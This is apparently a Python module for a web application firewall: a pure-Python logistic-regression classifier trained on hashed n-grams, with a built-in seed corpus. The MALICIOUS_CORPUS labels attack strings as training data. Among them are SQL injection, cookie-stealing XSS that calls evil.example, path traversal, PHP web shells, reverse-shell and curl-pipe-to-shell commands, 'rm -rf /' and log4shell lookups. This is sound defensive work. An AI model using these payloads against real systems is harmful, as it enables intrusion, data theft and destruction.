"""Offline-trained supervised WAF model.

This module implements the *supervised* half of the Pillar WAF machine-learning
stack — the equivalent of open-appsec's "Supervised Model". It is a linear
(logistic-regression) classifier trained **offline** on labelled request values
and shipped as a small JSON file.

How it differs from the unsupervised baseline
---------------------------------------------
The unsupervised model (see :mod:`pillar.waf.ml.baseline`) learns per-site
statistics of the *named* feature vector and flags values that deviate from the
site's own normal traffic. It needs no labels, adapts per site, and answers
"is this unusual *for this site*?".

The supervised model here learns from labelled attack/benign examples and
answers "does this look like a known attack pattern?". It uses the *hashed
n-gram* vector from :mod:`pillar.waf.ml.features`, so it captures payload
vocabulary (``union select``, ``${jndi:``, ``../``) rather than coarse
statistics. The two are complementary: the baseline catches novel deviations,
the supervised model catches known-bad shapes with high precision.

Everything is pure Python — no numpy, no scikit-learn, no compiled extensions —
so a stock cPanel interpreter can run it.
"""

from __future__ import annotations

import json
import math
import random
from collections.abc import Sequence
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from pillar_hub._vendor.logging_setup import get_logger
from pillar_hub._vendor.waf.features import HASH_DIM, vectorize

log = get_logger(__name__)

#: On-disk format version. Bump when the JSON layout changes incompatibly.
FORMAT_VERSION = 1

#: Marker written into model files so a wrong file type fails loudly.
MODEL_KIND = "pillar-waf-supervised"

#: Default decision threshold (probability of "malicious").
DEFAULT_THRESHOLD = 0.5

#: Default location of a persisted supervised model.
SEED_MODEL_PATH = Path.home() / ".pillar" / "waf" / "supervised-model.json"

#: Exponent clamp for the sigmoid; keeps ``exp`` far away from overflow.
_MAX_EXP = 60.0

#: Hyper-parameters used by :func:`build_seed_model`.
SEED_EPOCHS = 40
SEED_LR = 0.5
SEED_L2 = 1e-4
SEED_SEED = 0


class ModelFormatError(Exception):
    """Raised when a supervised model file is corrupt or uses an unknown format."""


def _sigmoid(z: float) -> float:
    """Numerically stable logistic function.

    The exponent is clamped to ``[-60, 60]`` so extreme scores cannot raise
    ``OverflowError`` and always map into ``(0, 1)``.
    """
    if z >= 0.0:
        return 1.0 / (1.0 + math.exp(-min(z, _MAX_EXP)))
    ez = math.exp(max(z, -_MAX_EXP))
    return ez / (1.0 + ez)


def _log_loss(prob: float, label: int) -> float:
    """Binary cross-entropy for one sample, clamped away from ``log(0)``."""
    p = min(max(prob, 1e-12), 1.0 - 1e-12)
    return -math.log(p) if label == 1 else -math.log(1.0 - p)


class SupervisedModel:
    """Logistic-regression classifier over hashed n-gram vectors.

    The model holds a sparse weight vector (``index -> weight``), a bias term
    and a decision threshold. Training is plain stochastic gradient descent on
    the binary cross-entropy loss with L2 regularization, which is enough for
    the low-dimensional, well-separated problem this model solves.
    """

    def __init__(
        self,
        *,
        hash_dim: int = HASH_DIM,
        threshold: float = DEFAULT_THRESHOLD,
    ) -> None:
        if hash_dim <= 0:
            raise ValueError("hash_dim must be positive")
        if not 0.0 <= threshold <= 1.0:
            raise ValueError("threshold must be within [0, 1]")
        self._hash_dim = hash_dim
        self._threshold = threshold
        self._weights: dict[int, float] = {}
        self._bias = 0.0
        self._trained = False
        self._trained_at: str | None = None
        self._samples = 0
        self._positives = 0
        self._negatives = 0
        self._epochs = 0
        self._lr = 0.0
        self._l2 = 0.0
        self._seed = 0

    # ------------------------------------------------------------------
    # Introspection
    # ------------------------------------------------------------------
    @property
    def hash_dim(self) -> int:
        """Dimension of the hashed feature space."""
        return self._hash_dim

    @property
    def threshold(self) -> float:
        """Decision threshold used when :meth:`predict` is called without one."""
        return self._threshold

    @property
    def bias(self) -> float:
        """Bias (intercept) term of the linear model."""
        return self._bias

    @property
    def weights(self) -> dict[int, float]:
        """Copy of the sparse weight vector."""
        return dict(self._weights)

    @property
    def is_trained(self) -> bool:
        """Whether :meth:`train` (or :meth:`load`) produced a usable model."""
        return self._trained

    @property
    def metadata(self) -> dict[str, object]:
        """Training metadata, suitable for status display or logging."""
        return {
            "trained_at": self._trained_at,
            "samples": self._samples,
            "positives": self._positives,
            "negatives": self._negatives,
            "epochs": self._epochs,
            "lr": self._lr,
            "l2": self._l2,
            "seed": self._seed,
            "hash_dim": self._hash_dim,
            "weight_count": len(self._weights),
            "threshold": self._threshold,
            "trained": self._trained,
        }

    # ------------------------------------------------------------------
    # Training
    # ------------------------------------------------------------------
    def train(
        self,
        samples: Sequence[tuple[str, int]],
        epochs: int = 10,
        lr: float = 0.1,
        l2: float = 1e-4,
        seed: int = 0,
    ) -> None:
        """Fit the model with stochastic gradient descent.

        Args:
            samples: ``(value, label)`` pairs where ``label`` is ``1`` for
                malicious and ``0`` for benign.
            epochs: Number of passes over the shuffled corpus.
            lr: SGD learning rate.
            l2: L2 regularization strength applied to touched weights.
            seed: Seed for the deterministic shuffle, so runs are reproducible.

        Raises:
            ValueError: If the corpus is empty, a label is not ``0``/``1``, or
                a hyper-parameter is out of range.
        """
        if not samples:
            raise ValueError("cannot train on an empty sample set")
        if epochs < 1:
            raise ValueError("epochs must be >= 1")
        if lr <= 0.0:
            raise ValueError("lr must be > 0")
        if l2 < 0.0:
            raise ValueError("l2 must be >= 0")

        data: list[tuple[str, int]] = []
        positives = 0
        for value, label in samples:
            if label not in (0, 1):
                raise ValueError(f"label must be 0 or 1, got {label!r}")
            data.append((value, label))
            positives += label

        self._weights = {}
        self._bias = 0.0
        rng = random.Random(seed)

        for _ in range(epochs):
            rng.shuffle(data)
            for value, label in data:
                vec = vectorize(value, self._hash_dim)
                err = _sigmoid(self._dot(vec) + self._bias) - label
                weights = self._weights
                for index, x in vec.items():
                    w = weights.get(index, 0.0)
                    weights[index] = w - lr * (err * x + l2 * w)
                self._bias -= lr * err

        self._trained = True
        self._trained_at = datetime.now(UTC).isoformat(timespec="seconds")
        self._samples = len(data)
        self._positives = positives
        self._negatives = len(data) - positives
        self._epochs = epochs
        self._lr = lr
        self._l2 = l2
        self._seed = seed

    # ------------------------------------------------------------------
    # Inference
    # ------------------------------------------------------------------
    def score(self, value: str) -> float:
        """Return the probability in ``[0, 1]`` that ``value`` is malicious.

        Empty or whitespace-only values carry no signal and score ``0.0``. An
        untrained model also scores ``0.0``: a WAF must fail open rather than
        flag every request because no model was fitted yet.
        """
        if not self._trained:
            return 0.0
        if not value or not value.strip():
            return 0.0
        vec = vectorize(value, self._hash_dim)
        if not vec:
            return _sigmoid(self._bias)
        return _sigmoid(self._dot(vec) + self._bias)

    def predict(self, value: str, threshold: float | None = None) -> bool:
        """Classify ``value`` as malicious.

        Args:
            value: Request value to classify.
            threshold: Cut-off probability. ``None`` uses the model's own
                threshold (``0.5`` unless configured otherwise).
        """
        cut = self._threshold if threshold is None else threshold
        return self.score(value) >= cut

    def _dot(self, vec: dict[int, float]) -> float:
        """Sparse dot product, iterating whichever side is smaller."""
        weights = self._weights
        if len(vec) <= len(weights):
            return sum(w * weights.get(index, 0.0) for index, w in vec.items())
        return sum(w * vec.get(index, 0.0) for index, w in weights.items())

    # ------------------------------------------------------------------
    # Evaluation
    # ------------------------------------------------------------------
    def evaluate(
        self,
        samples: Sequence[tuple[str, int]],
        threshold: float | None = None,
    ) -> dict[str, float | int]:
        """Compute classification metrics for a labelled corpus.

        Returns a dict with ``accuracy``, ``precision``, ``recall``, ``f1``,
        ``tp``, ``fp``, ``tn``, ``fn`` and ``total``. Zero-division cases
        (no predicted positives, no actual positives, empty corpus) yield
        ``0.0`` rather than raising.
        """
        tp = fp = tn = fn = 0
        for value, label in samples:
            predicted = self.predict(value, threshold)
            if label == 1:
                if predicted:
                    tp += 1
                else:
                    fn += 1
            elif predicted:
                fp += 1
            else:
                tn += 1

        total = tp + fp + tn + fn
        accuracy = (tp + tn) / total if total else 0.0
        precision = tp / (tp + fp) if (tp + fp) else 0.0
        recall = tp / (tp + fn) if (tp + fn) else 0.0
        f1 = 2.0 * precision * recall / (precision + recall) if (precision + recall) else 0.0
        return {
            "accuracy": accuracy,
            "precision": precision,
            "recall": recall,
            "f1": f1,
            "tp": tp,
            "fp": fp,
            "tn": tn,
            "fn": fn,
            "total": total,
        }

    # ------------------------------------------------------------------
    # Persistence
    # ------------------------------------------------------------------
    def save(self, path: Path) -> None:
        """Write the model to ``path`` as compact JSON.

        Parent directories are created as needed. Weights are sorted by index
        so the file is byte-stable for a given model.
        """
        target = Path(path)
        target.parent.mkdir(parents=True, exist_ok=True)
        payload: dict[str, Any] = {
            "format_version": FORMAT_VERSION,
            "kind": MODEL_KIND,
            "hash_dim": self._hash_dim,
            "bias": self._bias,
            "threshold": self._threshold,
            "weights": [[index, weight] for index, weight in sorted(self._weights.items())],
            "metadata": {
                "trained_at": self._trained_at,
                "samples": self._samples,
                "positives": self._positives,
                "negatives": self._negatives,
                "epochs": self._epochs,
                "lr": self._lr,
                "l2": self._l2,
                "seed": self._seed,
                "hash_dim": self._hash_dim,
            },
        }
        target.write_text(
            json.dumps(payload, separators=(",", ":"), sort_keys=True),
            encoding="utf-8",
        )

    @classmethod
    def load(cls, path: Path) -> SupervisedModel:
        """Read a model from ``path``.

        Raises:
            ModelFormatError: If the file is unreadable, not JSON, has an
                unknown ``format_version``, or has malformed fields.
        """
        source = Path(path)
        try:
            raw = source.read_text(encoding="utf-8")
        except OSError as exc:
            raise ModelFormatError(f"cannot read model file {source}: {exc}") from exc

        try:
            data = json.loads(raw)
        except json.JSONDecodeError as exc:
            raise ModelFormatError(f"invalid JSON in model file {source}: {exc}") from exc

        if not isinstance(data, dict):
            raise ModelFormatError(f"model file {source} must contain a JSON object")

        version = data.get("format_version")
        if version != FORMAT_VERSION:
            raise ModelFormatError(
                f"unsupported model format_version {version!r} in {source} "
                f"(expected {FORMAT_VERSION})"
            )

        kind = data.get("kind", MODEL_KIND)
        if kind != MODEL_KIND:
            raise ModelFormatError(f"unexpected model kind {kind!r} in {source}")

        hash_dim = data.get("hash_dim")
        if not isinstance(hash_dim, int) or isinstance(hash_dim, bool) or hash_dim <= 0:
            raise ModelFormatError(f"invalid hash_dim {hash_dim!r} in {source}")

        bias = data.get("bias")
        if not isinstance(bias, (int, float)) or isinstance(bias, bool):
            raise ModelFormatError(f"invalid bias {bias!r} in {source}")

        threshold = data.get("threshold", DEFAULT_THRESHOLD)
        if not isinstance(threshold, (int, float)) or isinstance(threshold, bool):
            raise ModelFormatError(f"invalid threshold {threshold!r} in {source}")

        raw_weights = data.get("weights")
        if not isinstance(raw_weights, list):
            raise ModelFormatError(f"invalid weights in {source}: expected a list")

        weights: dict[int, float] = {}
        for entry in raw_weights:
            if not isinstance(entry, (list, tuple)) or len(entry) != 2:
                raise ModelFormatError(f"invalid weight entry {entry!r} in {source}")
            index, weight = entry
            if not isinstance(index, int) or isinstance(index, bool):
                raise ModelFormatError(f"invalid weight index {index!r} in {source}")
            if not 0 <= index < hash_dim:
                raise ModelFormatError(f"weight index {index} out of range in {source}")
            if not isinstance(weight, (int, float)) or isinstance(weight, bool):
                raise ModelFormatError(f"invalid weight value {weight!r} in {source}")
            weights[index] = float(weight)

        meta = data.get("metadata")
        if meta is not None and not isinstance(meta, dict):
            raise ModelFormatError(f"invalid metadata in {source}: expected an object")
        meta = meta or {}

        model = cls(hash_dim=hash_dim, threshold=float(threshold))
        model._weights = weights
        model._bias = float(bias)
        model._trained = True
        model._trained_at = _as_str(meta.get("trained_at"))
        model._samples = _as_int(meta.get("samples"))
        model._positives = _as_int(meta.get("positives"))
        model._negatives = _as_int(meta.get("negatives"))
        model._epochs = _as_int(meta.get("epochs"))
        model._lr = _as_float(meta.get("lr"))
        model._l2 = _as_float(meta.get("l2"))
        model._seed = _as_int(meta.get("seed"))
        return model


def _as_int(value: object) -> int:
    """Coerce a JSON scalar to ``int``, defaulting to ``0``."""
    if isinstance(value, bool):
        return 0
    if isinstance(value, int):
        return value
    if isinstance(value, float):
        return int(value)
    return 0


def _as_float(value: object) -> float:
    """Coerce a JSON scalar to ``float``, defaulting to ``0.0``."""
    if isinstance(value, bool):
        return 0.0
    if isinstance(value, (int, float)):
        return float(value)
    return 0.0


def _as_str(value: object) -> str | None:
    """Return ``value`` if it is a string, else ``None``."""
    return value if isinstance(value, str) else None


def evaluate(
    model: SupervisedModel,
    samples: Sequence[tuple[str, int]],
    threshold: float | None = None,
) -> dict[str, float | int]:
    """Convenience wrapper around :meth:`SupervisedModel.evaluate`."""
    return model.evaluate(samples, threshold)


# ----------------------------------------------------------------------
# Built-in seed model
# ----------------------------------------------------------------------
#: Realistic benign request values: emails, slugs, ids, prices, dates, search
#: terms, JSON fragments, image names.
BENIGN_CORPUS: tuple[str, ...] = (
    "user@example.com",
    "john.doe@gmail.com",
    "support@company.co.uk",
    "newsletter-signup",
    "product-12345",
    "2024-06-15",
    "2024-06-15T10:30:00Z",
    "19.99",
    "$1,299.00",
    "search?q=blue+running+shoes",
    "category/electronics/laptops",
    "page=2&sort=price_asc",
    "en-US",
    "USD",
    "order_id=8842",
    "sku: ABC-123-XYZ",
    "first_name=Jane",
    "last_name=O'Brien",
    "phone=+1-555-0100",
    "address=123 Main Street",
    "city=San Francisco",
    "zip=94105",
    "img_20240615_103000.jpg",
    "photo-1531234567890-abcdef123456",
    "logo.svg",
    "banner_1200x628.png",
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==",
    '{"name":"widget","price":19.99,"in_stock":true}',
    '{"page":1,"per_page":25}',
    "utm_source=google&utm_medium=cpc&utm_campaign=spring_sale",
    "ref=homepage_hero",
    "lang=en&region=us",
    "token=abc123def456",
    "session_id=9f8e7d6c5b4a",
    "color=#ff6600",
    "size=XL",
    "quantity=3",
    "discount=SAVE20",
    "coupon=WELCOME10",
    "news",
    "about-us",
    "contact",
    "privacy-policy",
    "terms-and-conditions",
    "blog/2024/06/how-to-choose-a-laptop",
    "how to bake sourdough bread",
    "best running shoes for flat feet",
    "weather forecast tomorrow",
    "python list comprehension tutorial",
    "cheap flights to paris",
    "user/profile/settings",
    "api/v1/products?limit=20&offset=0",
    "true",
    "false",
    "null",
    "2024",
    "en",
    "asc",
    "price desc",
    "hello world",
    "49.95",
    "order-9911",
    "page=3",
    "img_001.png",
    "2023-01-01",
    "en-GB",
    "blog/post-42",
    "user/settings",
    '{"a":1}',
    "hello",
    "newsletter",
    "product-slug-here",
    "search?q=red+shoes",
)

#: Realistic malicious request values: SQLi, XSS, traversal, PHP/shell
#: injection, encoded payloads, template injection, log4shell.
MALICIOUS_CORPUS: tuple[str, ...] = (
    "' OR '1'='1",
    "1' OR 1=1 --",
    "admin'--",
    "'; DROP TABLE users; --",
    "UNION SELECT username, password FROM users",
    "1 UNION ALL SELECT NULL, NULL, NULL--",
    "' AND SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' OR 'x'='x",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    "' UNION SELECT * FROM information_schema.tables--",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "'; EXEC xp_cmdshell 'dir'; --",
    "<script>alert(1)</script>",
    "<script>document.cookie</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(document.domain)",
    '"><svg/onload=alert(1)>',
    "<body onload=alert('XSS')>",
    "<iframe src=javascript:alert(1)>",
    "'><script>fetch('//evil.example/'+document.cookie)</script>",
    "<script>new Image().src='http://evil.example/?c='+document.cookie</script>",
    "onerror=alert(1)",
    "../../../../etc/passwd",
    r"..\..\..\windows\win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//etc/passwd",
    "/etc/shadow",
    r"C:\Windows\System32\cmd.exe",
    "../../../wp-config.php",
    "/proc/self/environ",
    "file:///etc/passwd",
    "%00../../etc/passwd",
    "<?php system($_GET['cmd']); ?>",
    "<?php eval(base64_decode('ZWNobyAiaGk7')); ?>",
    "<?= `id` ?>",
    "php://filter/convert.base64-encode/resource=index.php",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
    "expect://id",
    "'; include($_GET['page']); ?>",
    "system('cat /etc/passwd')",
    "eval($_POST['code'])",
    "; cat /etc/passwd",
    "| whoami",
    "`id`",
    "$(curl http://evil.example/x.sh|sh)",
    "&& rm -rf /",
    "'; nc -e /bin/sh 10.0.0.1 4444; #",
    "${jndi:ldap://evil.example/a}",
    "${jndi:rmi://10.0.0.1:1099/exploit}",
    "${${lower:j}ndi:ldap://x/a}",
    "{{7*7}}",
    "{{config.__class__.__init__.__globals__}}",
    "<%= system('id') %>",
    "#{7*7}",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    r"\x3cscript\x3ealert(1)\x3c/script\x3e",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
    "gopher://127.0.0.1:6379/_INFO",
    "dict://127.0.0.1:11211/stat",
    "`uname -a`",
    "; ls -la",
    "| id",
    "&& cat /etc/passwd",
    "wget http://evil.example/shell.sh -O /tmp/x",
)


def build_seed_model() -> SupervisedModel:
    """Train and return the built-in seed model.

    The seed model lets the supervised detector work out of the box, before
    any site-specific training run. It is trained on :data:`BENIGN_CORPUS` and
    :data:`MALICIOUS_CORPUS` with the module-level ``SEED_*`` hyper-parameters.
    """
    samples: list[tuple[str, int]] = [(value, 0) for value in BENIGN_CORPUS]
    samples.extend((value, 1) for value in MALICIOUS_CORPUS)
    model = SupervisedModel()
    model.train(samples, epochs=SEED_EPOCHS, lr=SEED_LR, l2=SEED_L2, seed=SEED_SEED)
    return model


def load_or_seed(path: Path | None, persist: bool = False) -> SupervisedModel:
    """Load a model from ``path``, falling back to the built-in seed model.

    Args:
        path: Model file to load. ``None`` skips the disk entirely.
        persist: When true and ``path`` is given, write the seed model to
            ``path`` if no valid model was found there.

    Returns:
        A trained :class:`SupervisedModel`. A corrupt or unsupported file is
        logged and replaced by the seed model rather than raising, so a bad
        model file can never take the WAF offline.
    """
    if path is not None:
        target = Path(path)
        if target.exists():
            try:
                return SupervisedModel.load(target)
            except ModelFormatError as exc:
                log.warning("ignoring invalid supervised model %s: %s", target, exc)

    model = build_seed_model()
    if persist and path is not None:
        try:
            model.save(Path(path))
        except OSError as exc:
            log.warning("could not persist seed model to %s: %s", path, exc)
    return model


__all__ = [
    "BENIGN_CORPUS",
    "DEFAULT_THRESHOLD",
    "FORMAT_VERSION",
    "MALICIOUS_CORPUS",
    "MODEL_KIND",
    "SEED_MODEL_PATH",
    "ModelFormatError",
    "SupervisedModel",
    "build_seed_model",
    "evaluate",
    "load_or_seed",
]
